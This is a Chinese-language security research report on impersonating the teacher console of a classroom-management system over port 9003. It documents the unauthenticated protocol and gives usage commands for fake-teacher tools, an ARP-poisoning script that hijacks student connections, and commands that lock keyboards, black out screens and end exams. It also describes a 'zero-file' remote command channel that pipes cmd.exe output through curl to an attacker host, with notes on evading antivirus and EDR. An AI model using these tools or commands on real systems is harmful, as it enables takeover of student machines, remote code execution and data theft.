# 冒充教师端：9003 业务通道伪造可行性、协议规范与 fake_teacher 工具

- 目标：回答“能否在学生机上冒充教师端，向其他学生机下发指令”，给出协议级证据、可复现工具与实机验证。
- 方法：课堂抓包（`/analyze/抓包1(教师机192.168.1.200)等2个文件/已过滤.pcapng`，705 s、149 773 包）+ REA/Ghidra 静态逆向 + 自写工具 + GitHub Actions 实机运行。
- 前置报告：`../remotecommand/00_OVERVIEW.md`（§A 认证缺失/分派器）、`../student/01_FULL_REVERSE.md`（§13.16 命令表）、`../channelscan/01_FULL_REVERSE.md`（7777 广播）、`../behaviorcontrol/01_FULL_CHAIN.md`（cmd 500→8454 实施链）、`../screenbroadcast/60_multirender_control_8040.md`（同场景端口）。

> 结论先行：**协议层不存在任何身份认证**。学生端是 TCP 客户端、教师端是服务端（默认 `:9003`，`skin/core.conf` 的 `/ConnectPort/9003/`）；帧分派器 `StudentLogic!FUN_10076160` 只按 `cmd/f1/f2` 分支，无 token、签名、证书或 TLS（REA 复核：62 个 cmd 分支、110 626 code units 伪码中认证类关键字 0 命中、导入表无 TLS/证书校验库，见 §10）。**因此“谁占据了学生配置中的那个教师 IP:9003，谁就是教师”**。要让学生对“攻击者”发起连接，只需在二层冒充该教师 IP（同网段 ARP 欺骗/静态 ARP 抢占），或直接改写学生端配置的教师 IP。

---

## §0 结论速览

| # | 结论 | 证据 |
|---|------|------|
| 1 | 学生端是 TCP 客户端，教师端是监听 `9003` 的服务端 | 抓包 stream 11/62：`192.168.1.57:52990/60110 → 192.168.1.200:9003`；`StudentLogic!Ordinal_4(connect)` 唯一封装 `FUN_100312c0`，经 `FUN_10036ae0`/`FUN_1003a410`（asio async_connect）由上层端点参数驱动（REA `ev_e6893ae6…` / `ev_a0f0f3c6…`：目标端点来自调用方 `param_6+0x20`） |
| 2 | 帧格式 `[u32 frameLen][u32 cmd][u32 f1][u32 f2][u32 f3][payload]`，`frameLen=16+len(payload)`，线上长 `4+frameLen` | 343 帧抓包全量解帧并按公式重编码，**0 字节差异** |
| 3 | 分派器无认证：只比较 `cmd`，并用 `f1/f2` 做分支；无来源 IP/MAC 校验 | `FUN_10076160`（REA：伪码 110 626 code units、**62 个 cmd 分支**、认证类关键字 0 命中；evidence `ev_63d6e7d9…`，parent `ev_317d318c…`）；报告 `../remotecommand/00_OVERVIEW.md` §A.2 |
| 4 | 教师→学生首个帧在 TCP 建连后立即下发，无需学生先发帧 | 抓包：教师 `cmd 24` @30.736 s（会话建立 30.669 s），学生 `cmd 6` @30.808 s |
| 5 | 最高危害命令：`cmd 500` 行为管控策略 → 学生本机 `127.0.0.1:8454` → DeviceControl 实际执行 | `../behaviorcontrol/01_FULL_CHAIN.md`；抓包 cmd 500 payload 与 8454 入包字节一致 |
| 6 | 教师端缩略图请求为 `cmd 89`（`f1=64`，空载荷），约每 5 s 一次；学生回 `cmd 43`（同 `f1` + JPEG）作为在线/缩略图应答 | 抓包 26 个间隔多数 4.98–5.02 s；`f1` 为缩略图边长 |
| 7 | 学生发现教师 IP 不依赖 7777 广播：广播里的 `teacher_ip` 只被写日志/显示，不设置连接目标 | `FUN_1001bac0`→`FUN_101febc0`→`FUN_1001dc20`→`FUN_1001dcb0`（写日志文件） |
| 8 | 教师 IP 的实际来源：`Student.exe` 登录界面/缓存（`teacherIp`、`teacherMac.cache`、`LoginInterface.xml` 的 `comboteacherip`）→ 传给学生端逻辑；`StudentLogic` 无 `SetServer/Connect` 导出 | REA：`Student.exe` 字符串 `teacherIp` 3 处（`ev_1f818dad…`）、xref→`FUN_0049ca90`（DuiLib 登录界面初始化，`ev_5772e46d…`、`ev_5f072841…`）；`StudentLogic` 54 个导出无 `Connect/SetServer`（`ev_6854f4ac…`）；`FUN_100740f0` 只读 `SearchType/ConnectPort/SharedDeskTopAppBindPort/VirtualMachineType`（`ev_afef3b0d…`） |
| 9 | 本工具可逐字节复刻真实教师帧并可完成握手；本地与 Actions 均通过 | `tools/fake_teacher_9003.py --selftest` 9/9；Actions run `42503167722`、`42503473673`：模拟学生 `verdict=PASS`，收到 24/116/11/111/28/45/500 |
| 10 | 真实 `Student.exe` 在“未选定教师”状态下不会主动连任何教师 IP；7777 广播命中也不触发连接 | run `42503473673`：Student 已监听 `0.0.0.0:7777`，74 s 内无任何非回环 9003 外连；静态 `FUN_1001bac0→FUN_101febc0→FUN_1001dc20→FUN_1001dcb0` 只写日志 |
| 11 | 高危害命令语义已用 REA 逐支确认：`0x70`=键盘锁定（`"KeyBoardLock Enable/Disable()"`）、`0x0c`=切黑桌面（`L"NetTeachingBlackDesktop"`+`SwitchDesktop`）、`0x35`=结束考试（`"收取试卷"` 窗口消息）、`0x5f`=断网锁屏、`500`=行为管控载荷转发 | `ev_075f312b…`（0x70）、`ev_4cb9a801…`（0x0c）、`ev_6746f270…`/`ev_a98cd3a5…`/`ev_686a976b…`（0x35）、`ev_959f29b0…`（0x5f）、`ev_589b4b69…`（500），详见 §10 |
| 12 | 同广播域内 “ARP 投毒 + 占用教师 IP + 自建 9003” 可**完整劫持**学生连接（三层实验中已复现） | `tools/arp_lab_test.py`（netns+veth+bridge）：baseline/poison/restore 三段 8 项检查全 true，`verdict=PASS`，学生应答从 `reply-from-teacher` 切换为 `reply-from-attacker`，见 §5.5 |
| 13 | 交付 Py3.8 GUI 伪教师端（tkinter+ttk，vista 主题，缺失时自动回退），支持监听/自动握手/快捷命令/策略编辑/自定义帧/7777 广播/缩略图请求/日志导出 | `tools/fake_teacher_9003_gui.py`：`--selftest` OK、Python 3.8 实跑 OK、Xvfb 截图见 §4.5 |
| 14 | **零文件命令通道（研究结论，未采用）**：用 `cmd 0x0D` 让目标执行任意命令（`cmd.exe /k <Para>`），结果经 `curl.exe` POST 或 SMB 写回；全程不落盘、不起脚本解释器。因需先占据学生配置的教师 IP，按用户决定不作为交付方案，实际改用 9030 单命令模式（[`../mmpc/04`](../mmpc/04_9030_SINGLE_COMMAND.md)） | `tools/zero_file_cmd_9003.py`；Actions run `43262710796`：`verdict=PASS`，三条命令 rc=0，回传 `runnervmm7ud1\runneradmin`、`runnervmm7ud1`、`Microsoft Windows [Version 10.0.26100.33674]`，`kill3_bat_exists=False`，见 §4.6 |

**前提与限制（务必按此建模）**：冒充者必须让学生真的连到自己——即占据学生端配置/选定的教师 IP（L2 ARP 欺骗、静态 ARP/网关劫持、或改学生配置）。该前提在实验室二层环境（netns+veth）已完整复现（§5.5 PASS）；真实校园网仍取决于同 VLAN、交换机端口隔离/DAI、静态 ARP、无线客户端隔离等现场条件，见 §6。

---

## §1 9003 线上帧格式

### 1.1 字节布局

```
offset 0   u32 LE  frameLen      = 16 + len(payload)
offset 4   u32 LE  cmd
offset 8   u32 LE  f1
offset 12  u32 LE  f2
offset 16  u32 LE  f3
offset 20  ...     payload       (len = frameLen - 16)
线上总长 = 4 + frameLen = 20 + len(payload)
```

抓包校验样例：

| 帧 | cmd | payload | frameLen | 线上长 |
|----|-----|---------|----------|--------|
| 教师 `cmd 24` | 24 | 40 | 56 | 60 |
| 教师 `cmd 45` | 45 | 355 | 371 | 375 |
| 教师 `cmd 500` | 500 | 140 | 156 | 160 |
| 学生 `cmd 43`（64×64 缩略图 JPEG） | 43 | 1085 | 1101 | 1105 |
| 教师 `cmd 89`（缩略图请求） | 89 | 0 | 16 | 20 |

### 1.2 f1/f2/f3 的实测语义

- `f3`：**不统一**。`cmd 45/111/116` 的 `f3 == len(payload)`；`cmd 500` 的 `f3 == len(payload) - 1`（payload 尾部多一个 `\0`）；`cmd 24/28/11/89` 的 `f3 == 0`。工具按命令分别处理并自校验。
- `f1`：子类型/选择器。`cmd 11` 使用 `f1=1`；`cmd 89` 的 `f1` 是缩略图边长（抓包 64，部分部署 0x100=256）；`cmd 43` 必须回显该 `f1`；`cmd 95/97` 等用 `f1` 选分支。
- `f2`：仅在少数命令参与分支（如 `cmd 57` 的 `f2==1`；`cmd 77/78` 的考试状态翻转）。

### 1.3 编码细节（工具已复刻）

- 字符串载荷两种风格并存：句柄/花名册类为 **UTF-16LE 无 BOM**（如 cmd 24/28/11、学生 cmd 6/11）；配置/策略类为 **UTF-8/GBK 混合 JSON**（JSON 键值间为 3 空格缩进，`"key" : value`）。
- `cmd 500` 的 `tipInfo` 为 **GBK** 编码中文，整帧 payload 末尾带 `\0`。
- `cmd 24` 载荷为 UTF-16LE 的 `{\n   "enable" : 1\n}\n`，**不是** ASCII JSON。

---

## §2 教师端（服务端）行为与握手时序

抓包 stream 11（学生演示/监看场景，学生向教师推屏）：

| 相对时间 | 方向 | 帧 |
|---------|------|-----|
| 30.669 s | TCP | 学生 `192.168.1.57:52990 → 192.168.1.200:9003` 建立 |
| 30.736 s | 教师→学生 | `cmd 24` `{"enable":1}`（40 B，UTF-16LE） |
| 30.777 s | 教师→学生 | `cmd 116` 奖励/花花信息（97 B JSON） |
| 30.808 s | 学生→教师 | `cmd 6` 身份串 `/VOIPC57/Administrator/<时间>//2/0/0/<MAC>/192.168.1.57/` |
| 30.827 s | 教师→学生 | `cmd 11` `f1=1` 名单 `/1/0/0///0/0/1/1234/1244/` |
| 30.855 s | 学生→教师 | `cmd 11` `$1234$1244$$$AUTO$` |
| 30.855 s | 教师→学生 | `cmd 45` 配置 JSON（355 B：`assist_ip`、`controller_port:8040`、`fileTransferPort:8555`、`screenUdpVerityPort:7788`、`transferType:"multicast"`、`waitseconds:80` 等） |
| 之后 | 双向 | 教师 `cmd 89` 缩略图请求每 ~5 s（f1=64）；学生回 `cmd 43` 缩略图 JPEG（回显 f1） |

要点：**教师方向不需要学生先发任何帧**；学生身份帧（cmd 6）在 V10.9.1.5145 抓包中是收到教师 `cmd 0x5C` 身份请求后的应答（`f3` 必须等于 UTF-16LE 载荷长度；旧版抓包中也见建连后直接发送，故伪学生端可对 `0x5C` 应答并在短暂等待后兜底发送），服务端是否校验未见任何校验逻辑。

---

## §3 命令面（教师→学生）与危害分级

`StudentLogic!FUN_10076160` 共 **62 个 cmd 分支**（REA 复核，`ev_63d6e7d9…`），完整语义表见 `../student/01_FULL_REVERSE.md` §13.16。下表只列“已抓包实见”和“高危害且静态分支明确”的命令；**语义为接收端处理逻辑的静态归属，不等于已逐条实机验证**。

### 3.1 抓包实见的教师帧

| cmd | f1/f2/f3 | 载荷 | 说明 |
|-----|----------|------|------|
| 24 | 0/0/0 | UTF-16LE `{"enable":1}` | 开启某项能力（会话首个帧） |
| 116 | 0/0/97 | JSON `curflowernum/ip/name/totalflowernum` | 奖励红花信息 |
| 11 | 1/0/0 | UTF-16LE `/1/0/0///0/0/1/1234/1244/` | 名单/分组下发 |
| 111 | 0/0/139 | JSON `autosign/ip/mac/name/pcname/shownum/stunum` | 自动签到策略 |
| 28 | 0/0/0 | UTF-16LE `{"LimitFileSize":0}` | 文件大小限制 |
| 45 | 0/0/355 | JSON 配置 | 学生端运行参数（含 8040/8555/7788 端口、组播模式、等待秒数） |
| 500 | 0/0/139 | JSON `CtrlCode/sendState/serverIp/tipInfo` | **行为管控策略**，学生端转 `127.0.0.1:8454` |
| 89 | 64/0/0 | 空 | 缩略图请求（f1=边长） |
| 92/105/67/95 | 0/0/0 | 空 | 单一动作/查询类 |

### 3.2 高危害命令（REA 逐支复核后的语义）

下表语义均由 REA 在 `StudentLogic.dll` 上复核（分派器 `FUN_10076160` 的分支体 + 被调函数伪码/字符串），evidence id 见 §10；未复核项明确标注。

| cmd | 语义（REA 复核） | 关键依据 |
|-----|------------------|----------|
| 500 (`0x1f4`) | **行为管控策略**：分支 `memcpy` 载荷（长度 `sStack_3e508`）后走 `FUN_1008e6c0`/`FUN_1003cb40`；策略最终注入本机 `127.0.0.1:8454` | 分支伪码 `ev_589b4b69…`、`ev_9d36e363…`；8454 链路见 `../behaviorcontrol/01_FULL_CHAIN.md`（静态精确转发链仍为推断，抓包 0.13–0.14 s 到达 8454） |
| 12 (`0x0c`) | **黑屏肃静 = 切黑桌面**：分支调用 `FUN_1008ac40`，其伪码含 `L"NetTeachingBlackDesktop"`、`SwitchDesktop(DAT_102a86b4)`、`SetTimer`，并带幂等标志 `*(char*)(in_ECX+8)` | 分支 `ev_7eb79916…`；`FUN_1008ac40` 伪码 `ev_4cb9a801…` |
| 70 (`0x70`) | **键盘锁定**：分支调用 `FUN_1007fa80(param_1)`，其伪码显式打印 `"KeyBoardLock Enable()"`（param_1==0）与 `"KeyBoardLock Disable()"`（非 0），并调用 `FUN_10074a10`/`FUN_10074810` | 分支 `ev_9d36e363…`；`FUN_1007fa80` 伪码 `ev_075f312b…` |
| 95 (`0x5f`) | **断网后锁定**：`f1==1` 时置 `p_Stack_3e518[0x2f4]=1`，并调 `FUN_10088360` 等锁屏初始化 | 分支伪码 `ev_959f29b0…`；`LockScreen` 宽字符串在分发器内被引用（`0x10075e21`/`0x10075e8e`，`ev_8dd4544a…`/`ev_6cba3d79…`），但“该字面量专属于 0x5f 分支”仍以 f1 条件为准 |
| 10 (`0x0a`) | **短文本消息（≤256 B 缓冲）**：分支 `memcpy` 到 `0x100` 缓冲后调用 `FUN_100136c0` + `FUN_1006f890` 转发 | 分支伪码（`FUN_10076160`）；与 `0x10`（收发消息文本，20 KB 缓冲）同构 |
| 47 (`0x2f`) | 发文件：分支调用 `FUN_1003cb40` + `FUN_1020ebf1` | 分支调用图（`/tmp/branch_map.json`） |
| 53 (`0x35`) | **结束考试 = 对“收取试卷”窗口发消息**：`"收取试卷"` 的 UTF-16 字节在 `0x1023b5e8`，其唯一 xref `0x100793de` **落在分发器 `FUN_10076160` 内**；分支体可见 `FindWindowW`/`SendMessageW` | `search_bytes 3665D653D58B7753` → `ev_6746f270…`；`xrefs 0x1023b5e8` → `ev_a98cd3a5…`；`resolve_containing_procedure 0x100793de` → `ev_686a976b…`（body `0x10076160–0x1007be5d`） |
| 123 (`0x7b`) | 远程监视（继承旧报告） | 分支存在，本轮未逐支重读 |

> 行为管控：`CtrlCode & 1` = 禁网、`& 2` = 恢复网络、`& 4/8` = 设备/进程控制、`& 0x10/0x100/0x1000/0x10000` 为其它维度（见 `../devicecontrol/01_FULL_REVERSE.md` §7.2）。抓包样本 `CtrlCode = -1140850671` 同时置了多个维度。

---

## §4 伪造工具：`tools/fake_teacher_9003.py`

纯 Python 3.8、**零第三方依赖**，只发送协议帧，不修改本机。

### 4.1 能力

| 参数 | 作用 |
|------|------|
| `--listen 0.0.0.0:9003` | 作为“教师”监听；端口可改 |
| `--handshake` | 连接建立后立即发抓包复刻的教师启动序列（24/116/11/111/28/45） |
| `--policy` / `--policy-file` | 立即下发 `cmd 500` 行为管控策略（默认 `CtrlCode=-1140850671`，GBK `tipInfo`，尾 `\0`） |
| `--script plan.json` | 按时间表发送任意帧：`{"delay":0.5,"cmd":12,"f1":0,"f2":0,"f3":0,"payload_hex|payload_text|payload_utf16|payload_json|payload_file":...}` |
| `--replay follow.txt` | 回放 `tshark -z follow,tcp,raw` 抓包中的**真实教师帧** |
| `--heartbeat 5` | 周期发送 `cmd 89 f1=64` 缩略图请求（历史命名 heartbeat；默认 5 s，0 关闭） |
| `--broadcast-channel 2 --broadcast-ip <ip>` | 额外发送 7777 教师广播 `{channel,checksum,msg_id:"teacherip",teacher_ip}`（checksum 为真实算法的 6 位奇偶交替随机数） |
| `--selftest` | 对内置 9 类真实教师帧做**逐字节**编解码自校验 |
| `--decode <hex/file>` | 离线解帧并打印命令表 |

### 4.2 三种典型用法

```bash
# 1) 直接发行为管控策略（学生已连到本机 9003 时立即生效）
python tools/fake_teacher_9003.py --listen 0.0.0.0:9003 --policy --heartbeat 5 --dump

# 2) 完整“教师启动 + 黑屏 + 键盘锁 + 策略”时序
cat > plan.json <<'JSON'
[{"delay":0.5,"cmd":12,"payload_text":""},
 {"delay":2.0,"cmd":70,"payload_text":""},
 {"delay":2.0,"cmd":500,"payload_file":"policy.json"}]
JSON
python tools/fake_teacher_9003.py --listen 0.0.0.0:9003 --handshake --script plan.json

# 3) 抓包回放（验证/复现）
tshark -r capture.pcapng -q -z follow,tcp,raw,11 > follow_11.txt
python tools/fake_teacher_9003.py --listen 0.0.0.0:9003 --replay follow_11.txt --once
```

配套 `tools/fake_student_9003.py`：模拟学生连入、按 `0x5C` 回身份帧、按 `0x59` 回缩略图，并校验教师帧的 `f3/len/NUL` 不变式，供 CI 与本地测试。

### 4.4 ARP 前置脚本（可选）

`tools/arp_teacher_poison.py`（需 `pip install scapy`、root/admin）把本机放到“学生配置的教师 IP”上：

```bash
python tools/arp_teacher_poison.py --iface eth0 \
    --victim 192.168.1.57 --victim-mac <学生MAC> \
    --teacher-ip 192.168.1.200 --teacher-mac <教师MAC>
```

它周期性向学生发 ARP 应答（`teacher_ip -> 攻击者 MAC`），Ctrl-C 时回发真实映射恢复。仅在**同广播域、无 DAI/端口安全/静态 ARP/无线隔离**的授权环境可用；这是纯二层操作，请先确认网络条件与授权边界。

### 4.5 图形化控制台 `tools/fake_teacher_9003_gui.py`

在 CLI 工具之上提供 `tkinter + ttk` 界面（Python 3.8 兼容，主题优先 `vista`，缺失时依次回退 `winnative/clam/alt/default`）：

- **监听/连接**：绑定 IP、端口、学生名/IP、教师 IP；客户端接入后自动发握手序列（可关）。
- **快捷命令**：一键握手（24/116/11/111/28/45）、发送当前策略 500、配置 45、键盘锁 70、黑屏 0c、结束考试 35、缩略图请求 89。
- **行为管控面板（全部为下拉式业务控件，不需要手填控制码）**：
  - 网络管控：下拉「不限制 / 禁止外网（Disable NetWork）」→ 选“禁止外网”置 `CtrlCode |= 0x1`，选“不限制”即清除。
  - 程序管控：下拉「不启用 / 黑名单模式 / 白名单模式 / 停止管控」→ 分别置 `0x100|0x10`、`0x100|0x100000`、`0x8`；旁边「程序动作」下拉「阻止运行(act=1)/允许运行(act=0)」。
  - 程序限制列表：每行一个程序路径，发送时按上面的动作生成 `apps` 数组。
  - USB 管控：下拉「不启用 / 开启 USB 管控(0x1000) / 停止 USB 管控(0x4)」。
  - 外设 FbdAssets：下拉「不启用 / 开启外设开关」→ `0x10000`。
  - 常用方案下拉：禁止外网、解除网络限制、程序黑名单/白名单管控、停止应用管控、开启/停止 USB 管控、全部解除（一键套用）。
  - 实时预览：显示合成后的 `CtrlCode`（十六进制+有符号十进制）与动作列表；「手动 CtrlCode」勾选后才允许高级用户直接输入数值。
  - 策略类型位 `0xBC000000`（`(CtrlCode & 0xBC000000) == 0xBC000000` 校验）由工具自动带上；tipInfo 走 GBK，payload 尾 `\0`、`f3=len-1`。
- **自定义帧**：cmd/f1/f2/f3 + payload（gbk/json/utf16/hex/text 五种编码）。
- **辅助通道**：7777 频道广播（channel/教师 IP/间隔）、`cmd 89` 周期缩略图请求。
- **日志**：实时显示收发帧（cmd 名、f1/f2/f3、长度、payload 预览），可清空/导出。

自检（无窗口，CI 可用）：`python tools/fake_teacher_9003_gui.py --selftest` → `GUI selftest OK`；已用 Python 3.8 实跑通过，并用 Xvfb 渲染截图（`assets/fake_teacher_9003_gui.png`）。

```
python3 tools/fake_teacher_9003_gui.py          # 打开界面
python3 tools/fake_teacher_9003_gui.py --selftest
```

### 4.3 帧样本（可审计）

`tools/9003_teacher_frames.json` 保存抓包中 12 个教师帧的 `cmd/f1/f2/f3/payload_hex`，即工具内置夹具的来源。

### 4.6 零文件命令通道（研究结论，未采用）：`tools/zero_file_cmd_9003.py`

> **采用状态**：本节是因 9030 PowerShell 方案易被杀软误报而做的机制研究；按用户决定（需走 9030 而非 9003），**不作为交付方案**。实际采用的降噪路径是 [`../mmpc/04_9030_SINGLE_COMMAND.md`](../mmpc/04_9030_SINGLE_COMMAND.md) 的「9030 单命令」模式。本节内容保留作协议能力与备选通道记录。

**适用动机。** 通过 MMPC 9030 的 `killallproc` 投放 `kill3.bat` + PowerShell 下载执行器可以获得 SYSTEM 回连（`../mmpc/02_9030_RCE_REVERSHELL.md`），但 “写 .bat + PowerShell `-ExecutionPolicy Bypass` + 下载执行” 是杀软/EDR 的高危组合。若目标只需要“执行任意命令并拿回结果”，本工具提供一条**零落盘**的替代路径：不写文件、不起 PowerShell、不下载脚本，只借助已经具备签名与信任的 `cmd.exe`。

**协议依据。** 学生端分派器 `FUN_10076160` 的 `cmd 0x0D` 分支把载荷原样交给 `Student.exe`，再由 `systemoper.dll` 按 JSON 里的 `Path` 分派：

- `Path` 含 `cmd.exe` → `SYS_RunCommand(Para, Tag)` → `cmd.exe /k <Para>`；
- 否则 → `SYS_RunProcess(Path, Para)` → `ShellExecuteW`。

帧载荷是**原始 UTF-8 JSON**（不是 UTF-16、不是 9003 的其它 JSON 约定）：`{"Path":"cmd.exe","Para":"<命令>","Tag":<int>}`。`f3` 取 payload 长度，与抓包中 ASCII JSON 帧（cmd 45/111/116）一致。详见 `../remotecommand/00_OVERVIEW.md` §A 与 `§3.1` 帧样本。

**三条结果回传方式**（`--exfil`）：

| 模式 | Para 形态（Windows） | 特点 |
|------|----------------------|------|
| `http`（默认） | `<cmd> 2>&1 \| curl.exe -s --max-time 20 -H "Content-Type: text/plain" -X POST --data-binary @- "http://<攻击者>:8080/out" & exit` | Windows 10 1803+ 自带 `curl.exe`（签名的系统组件），输出即时可见；攻击者侧只需一个 HTTP 接收端 |
| `smb` | `<cmd> > "\\<主机>\\<共享>\\oe_out.txt" 2>&1 & exit` | 不依赖 curl，但需要能访问的 SMB 共享（凭据/权限） |
| `none` | `<cmd> & exit` | 纯盲执行 |

**用法。**

```bash
# 攻击者（需已占据学生配置的教师 IP，如 ARP 投毒 / IP 别名）
python tools/zero_file_cmd_9003.py --listen 0.0.0.0:9003 --handshake --policy clear \
    --cmd "whoami /priv" --cmd "ipconfig /all" \
    --exfil http --http-url-host 192.168.1.50 --http-bind 0.0.0.0:8080 \
    --linger 30 --out zero_file_out
# 结果：zero_file_out/teacher.json（发出的帧）、recv.jsonl（每条命令输出）
```

交互模式：`--interactive` 逐行输入命令，适合拿到会话后持续操作；`--target-os posix` 仅用于本地/实验室（`sh -c`）。

**实机验证。** `.github/workflows/zero_file_9003.yml`（windows-latest，同一 job 内起假教师 + 模拟学生）：

| run | 结果 | 说明 |
|-----|------|------|
| `43262220280` | ❌ 失败（测试端缺陷） | 三条 `cmd.exe` 返回 rc=3（curl "URL malformed"）：模拟学生用 `Popen([...])` 传参，Python 把 Para 里的双引号转义成 `\"`，cmd.exe 解析后 URL 畸形。**协议帧本身全部正确送达**（`seen` 含 24/116/11/111/28/45/500/13）。 |
| `43262710796` | ✅ PASS | 改为与真实学生一致的 `shell=True` 直接命令行（不再二次转义）。三条命令 rc=0，HTTP 回传逐条命中：`runnervmm7ud1\runneradmin`（whoami）、`runnervmm7ud1`（hostname）、`Microsoft Windows [Version 10.0.26100.33674]`（ver）；`kill3_bat_exists=False`；0x0D 线上帧 186–191 B。 |

本地另有 POSIX 闭环（`sh -c` + curl）：`verdict=PASS`，`id -u`=0、hostname 均成功回传。

**与 MMPC 方案对比。**

| 维度 | MMPC `killallproc` + PowerShell（现有方案） | 9003 `cmd 0x0D`（本备选） |
|------|--------------------------------------------|---------------------------|
| 权限 | SYSTEM（服务上下文） | 登录用户（Student.exe 会话）；若学生端以管理员运行则为管理员 |
| 落盘 | 写 `<安装目录>\kill3.bat`（内容原样）+ 下载 `rev_shell.ps1` | **零文件** |
| 解释器 | PowerShell `-ExecutionPolicy Bypass` + `IEX(DownloadString)` | 仅 `cmd.exe`（系统签名组件） |
| 传输 | 自建 TCP 回连（双向、交互强） | 每命令一次 HTTP POST / SMB 写；可用 `--interactive` 连续下发 |
| 前置条件 | UDP 9030 可达（无需教师身份） | 必须占据学生配置的教师 IP:9003（ARP/别名/改配置） |
| 杀软风险 | 高（脚本下载执行、写 .bat） | 低-中（可疑父进程 `Student.exe` 拉起 `cmd.exe` 仍是行为检测点） |
| 单条载荷上限 | UDP JSON ≤ 1023 B | 无 1023 限制，但受 `SYS_RunCommand` 实现与 Windows 命令行长度约束 |

**仍存在的检测面与限制。** ① EDR 若对 “`Student.exe` → `cmd.exe` → `curl.exe`” 的进程树做行为规则，仍可能告警（比脚本下载执行弱得多，但不是零风险）；② 输出回传是明文 HTTP/SMB，可被流量审计看到；③ `cmd.exe /k` 的真实语义会让 shell 常驻——真实学生端是否在命令结束后关闭 shell 取决于 `SYS_RunCommand` 实现，本工具用 `& exit` 主动结束；④ 本工具不解决“如何让学生连过来”这一前置，那部分见 §6 与 `tools/arp_teacher_poison.py`。

**边界。** 该工具只发送协议帧并提供结果接收端，不包含任何提权、持久化或自我传播逻辑；请在授权的教学/实验设备上使用。


---

## §5 验证

### 5.1 编解码（逐字节）

- 抓包两条会话共 **343 帧**（教师→学生 207、学生→教师 136），按 §1 公式解帧后重新编码，与原字节 **0 差异**。
- `--selftest`：9 类真实教师帧（含 cmd 500 的尾 `\0` 与 GBK 中文）逐字节比对通过；流式拼接/分片解析通过。

### 5.2 本地端到端（fake teacher → fake student）

```
python tools/fake_teacher_9003.py --listen 127.0.0.1:9106 --handshake --policy --heartbeat 2 --once
python tools/fake_student_9003.py --server 127.0.0.1:9106 --expect 24,45,111,28,500
```

结果：`verdict=PASS`，收到 24/116/11/111/28/45/500，`f3/len` 校验通过。

### 5.3 Actions 实机

- 工作流：`.github/workflows/fake9003.yml`（`workflow_dispatch`，输入：监听端口、存活时长、期望命令、是否拉起真实 MMPC/Student、7777 广播频道、`CtrlCode`）。
- 步骤：编解码自测 → 起假教师（9003 + 7777 广播）→ 可选拉起真实 `OE_MMPC` 服务并观察 60 s 内是否有真实 `Student.exe` 连入（含进程/UDP/TCP 快照）→ 模拟学生握手断言 → 汇总 artifact `fake9003_output`。
- 运行记录（公开仓库 `NYSkyfox/Os-Easy`，`main`）：

| run | 结论 | 关键证据 |
|-----|------|----------|
| `42502565794` | 失败（流程缺陷，非协议问题） | v1 跨 step 起假教师：listener 曾 `listening=True pid=7988`，但 step 结束后子进程被 runner 回收，模拟学生 `ConnectionRefusedError`，日志为空 |
| `42503040504` | 失败（流程缺陷） | v2 合并 step 但“先拉真实栈、再模拟学生”，且中途停掉教师 → 学生连接被拒 |
| `42503167722` | **通过** | 单 step + `python -u`：`student_exit=0`；`student_test.json` `seen={24:1,116:1,11:1,111:1,28:1,45:1,500:1}`、`missing=[]`、`errors=[]`、`verdict=PASS`；`listener.txt` `listening=True alive=True port=9003 pid=3868 teacher_stopped=True` |
| `42503473673` | **通过 + 真实栈观察** | 同上 PASS（pid=5268）；真实 `OE_MMPC` 服务启动后 74 s 快照：`Student.exe` 运行并监听 `0.0.0.0:7777`、`LissHelper/DeviceControl` 就位，`real_student_connect.txt`=`connections_total=1 real_non_loopback=0`（唯一连接是模拟学生的回环）；假教师 7777 广播持续发出但 Student 未发起 9003 连接 |

> 说明：v1/v2 的失败来自 GitHub Actions **Windows runner 的 job-object 回收**（跨 step 的 `Start-Process` 子进程会被连带结束）与停止时机，不是协议错误；最终版把“起教师→模拟学生→真实栈观察→停教师”放进同一个 pwsh step 并用 `python -u`，问题消失。真实 `Student.exe` 未连入等价于“现场必须已在登录界面/缓存中选定教师 IP”，这正好对应 §6 的攻击前提，不削弱 §1–§3。

### 5.4 真实 Student.exe 的实机行为（run 42503473673）

- 观察窗口：`OE_MMPC` 服务启动后按 2 s 采样 37 次（约 74 s），记录进程、UDP 端点与到假教师端口的 TCP 连接。
- `udp_05.txt`（约 +10 s）起：`0.0.0.0:7777 pid=6580`（`Student.exe`）持续监听；`procs_36.txt` 仍有 `Student:6580`、`MMPC:1632`、`LissHelper:2160`、`DeviceControl_x64:8052`。
- `tcp9003_*.txt` 除 `tcp9003_00.txt` 的 `127.0.0.1:59032 -> 127.0.0.1:9003`（模拟学生，`FinWait2`）外全空 ⇒ **真实 Student 没有任何外连**。
- 假教师同时每 3 s 向 `255.255.255.255:7777` 广播 `{"channel":2,"checksum":…,"msg_id":"teacherip","teacher_ip":"192.168.1.200"}`，进程日志显示广播正常（`[17:12:48]…[17:13:40]`），Student 端未见由此触发连接 ⇒ 与静态结论一致：7777 发现只更新显示/日志。
- 本轮还尝试用 `New-NetIPAddress –InterfaceAlias Loopback` 把 `192.168.1.200` 加为本机别名（模拟“已占据教师 IP”的终局），但 runner 上别名创建失败（`alias_192.168.1.200=False`），因此未能演示“Student 已配置教师 IP 时连到攻击者”的完整链路；该场景由 §6 的 ARP/改配置路径覆盖。

### 5.5 真实二层 ARP 劫持实验（netns + veth + bridge）

工具 `tools/arp_lab_test.py`（纯标准库，root + iproute2；不需要 scapy）在同一台 Linux 上建三个 network namespace：

```
arplab-t (教师 10.13.0.200 / MAC …0c)
     │ veth
   bridge arplab0
     │ veth
arplab-v (学生 10.13.0.57 / MAC …0b) ── veth ── arplab-a (攻击者 10.13.0.66 / MAC …0a)
```

每段都在教师侧与攻击者侧各起一个 9003 监听端，学生侧用最小客户端连 `10.13.0.200:9003` 并校验响应 payload 的标签（`reply-from-teacher` / `reply-from-attacker`），三段结果：

| 阶段 | 受害者 ARP（教师 IP → MAC） | 教师侧收到连接 | 攻击者侧收到连接 | 学生收到的应答 |
|------|------------------------------|----------------|------------------|----------------|
| baseline | `…0c`（教师） | 1 | 0 | `reply-from-teacher` |
| poison（攻击者发 ARP 应答并占用教师 IP 别名） | `…0a`（攻击者） | 0 | 1 | `reply-from-attacker` |
| restore（回发真实映射） | `…0c`（教师） | 1 | 0 | `reply-from-teacher` |

`checks` 8 项全部为 true，`verdict=PASS`（结果 JSON：`/tmp/arp_lab.json`）。结论：**只要学生与攻击者同广播域且学生通过“教师 IP”连接 9003，ARP 投毒即可把连接完整劫持到攻击者**；攻击者需要在二层宣称教师 IP（实验里用 IP 别名 + 自建 9003 服务，等价于 Windows 上“加 IP + bind 9003”）。

